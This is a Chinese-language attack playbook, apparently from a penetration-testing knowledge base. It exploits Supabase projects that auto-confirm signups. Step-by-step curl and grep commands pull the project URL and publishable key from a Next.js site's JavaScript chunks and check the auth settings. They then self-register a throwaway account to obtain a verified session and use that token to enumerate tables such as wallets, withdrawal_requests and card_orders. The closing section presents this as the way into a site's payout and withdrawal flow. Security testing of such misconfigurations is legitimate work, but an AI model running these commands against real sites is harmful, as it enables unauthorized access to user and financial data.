# Next.js 前端硬编码 Supabase publishable key + 开放注册自动确认（自助取得已验证会话）

## 适用/原理
目标为 Next.js（或任意前端 SPA）站点，前端 bundle 用 Supabase JS SDK 直连后端。Supabase 的 project URL 与 publishable(anon) key 天然"公开"（受 RLS 约束），但常见误配是：
- 项目 GoTrue 关闭了邮箱确认校验（`mailer_autoconfirm=true`）且允许注册（`disable_signup=false`），
- 同时业务表只做了 `authenticated` 粒度的 RLS（甚至未开 RLS）。

=> 任何人都能自助注册并立即拿到 `email_verified=true` 的 authenticated 会话，用它与正常用户完全等价的权限直连 PostgREST。

## 前置条件
- 目标站点公网可达，前端加载 Supabase SDK（chunk 里有 `createClient(`、`target92.example.com`、`sb_publishable_...`）。
- Supabase 项目 `/auth/v1/settings` 显示 `disable_signup=false` 且 `mailer_autoconfirm=true`。

## 步骤

### 1) 从前端 chunk 提取 project URL 与 key
先枚举 chunk（Next.js 常见路径 `/_next/static/chunks/*.js`，也可从首页 HTML 的 `<script src>` 里拿）：
```bash
# 批量拉所有 chunk 并 grep
for c in $(curl -s https://TARGET/ | grep -oE '/_next/static/chunks/[^"]+\.js' | sort -u); do
 curl -s "https://TARGET$c" | grep -oE 'createClient\("[^"]+"[^)]*\)' && echo " <- $c"
done
# 或已知 chunk 直接取
curl -s "https://TARGET/_next/static/chunks/44530001-2a95bb40d7cb4c97.js" \
 | grep -oE '(https://[a-z0-9]+\.supabase\.co|sb_publishable_[A-Za-z0-9_-]+|eyJ[A-Za-z0-9_-]{20,}\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)'
```
典型命中：
`(0,s(7071).UU)("https://<proj>.target92.example.com","sb_publishable_XXXX",{auth:{flowType:"implicit"}})`
（旧项目是 `eyJ...` 形式的 anon JWT key；新项目是 `sb_publishable_...`。）

### 2) 判配置（决定能不能自助注册）
```bash
curl -s -H "apikey: $KEY" "https://<proj>.target92.example.com/auth/v1/settings"
```
关注字段：
- `disable_signup: false` → 允许注册（必要）
- `mailer_autoconfirm: true` → 注册即 confirmed（关键，免邮箱）
- `external.email: true`、`external.anonymous_users`（匿名登录是否开，可作为备选路径）

### 3) 注册并取得已验证会话
```bash
EMAIL="test$(date +%s)@target91.example.com" # 用一次性邮箱域，避免留真实邮箱
curl -s -X POST "https://<proj>.target92.example.com/auth/v1/signup" \
 -H "apikey: $KEY" -H "Content-Type: application/json" \
 -d "{\"email\":\"$EMAIL\",\"password\":\"<Strong!Pass1>\"}"
```
成功返回 JSON 含 `access_token`（JWT，`sub`=用户 id）、`refresh_token`、`user.email_confirmed_at`/`email_verified=true`。
若 `mailer_autoconfirm=false`，则响应里 `session` 为 null / 提示需确认邮件 → 此路不通，转去看是否有 `anonymous_users` 或走其他凭据路径。

### 4) 用会话打 PostgREST（验证权限面）
```bash
TOK=<access_token>
curl -s "https://<proj>.target92.example.com/rest/v1/profiles?select=*&limit=5" \
 -H "apikey: $KEY" -H "Authorization: Bearer $TOK"
```
- 200 + JSON 行 → 该表对 authenticated 可读；继续按业务表名（wallets / card_orders / withdrawal_requests / orders / transactions 等）枚举。
- 401/403 + `42501` → RLS 拒绝，此用户身份无权。
- 空数组 `[]` → 表存在但 RLS 只放行自己的行（按 `user_id=auth.uid`），需换注入/参数化思路。

表名未知时可先探 OpenAPI：`GET /rest/v1/` （PostgREST root，若开启会返回全部表/视图的 OpenAPI 描述）。

## 判定（成立条件）
三条同时成立：
1. 前端 chunk 明文含 Supabase project URL + publishable/anon key；
2. `/auth/v1/settings` 返回 `disable_signup=false` 且 `mailer_autoconfirm=true`；
3. `POST /auth/v1/signup` 返回 `access_token` 且邮箱已验证（`email_verified=true` 或 `user.email_confirmed_at` 非空）。
=> "自助注册即得已验证会话"成立。

## 证伪条件 / 常见失败原因
- `/auth/v1/settings` 返回 `disable_signup=true` 或 `mailer_autoconfirm=false` → 不能自助拿已验证会话（可能需要邀请/管理员建号）。
- 返回 `{"message":"Signups not allowed for this instance"}` / `422` → 注册关闭。
- chunk 只出现 `target92.example.com` 但 key 被服务端代理隐藏（真正走自建 BFF）→ 前端 key 无用，转打服务端接口。
- 注册成功但所有 REST 表都 401/空 → RLS 正确，publishable key 暴露本身无实际危害（severity 降级）。
- 注意 rate limit：GoTrue 对同 IP 的 signup 有限速，别连刷。

## 用途定位
这是"以合法注册用户身份"进入资金链路（发起代付/提现、卖卡单等）的前置取会话步骤，本身是信息泄露+认证配置缺陷（medium）；真正危害取决于后端 RLS 与业务接口授权，需继续验证读写面后才升级。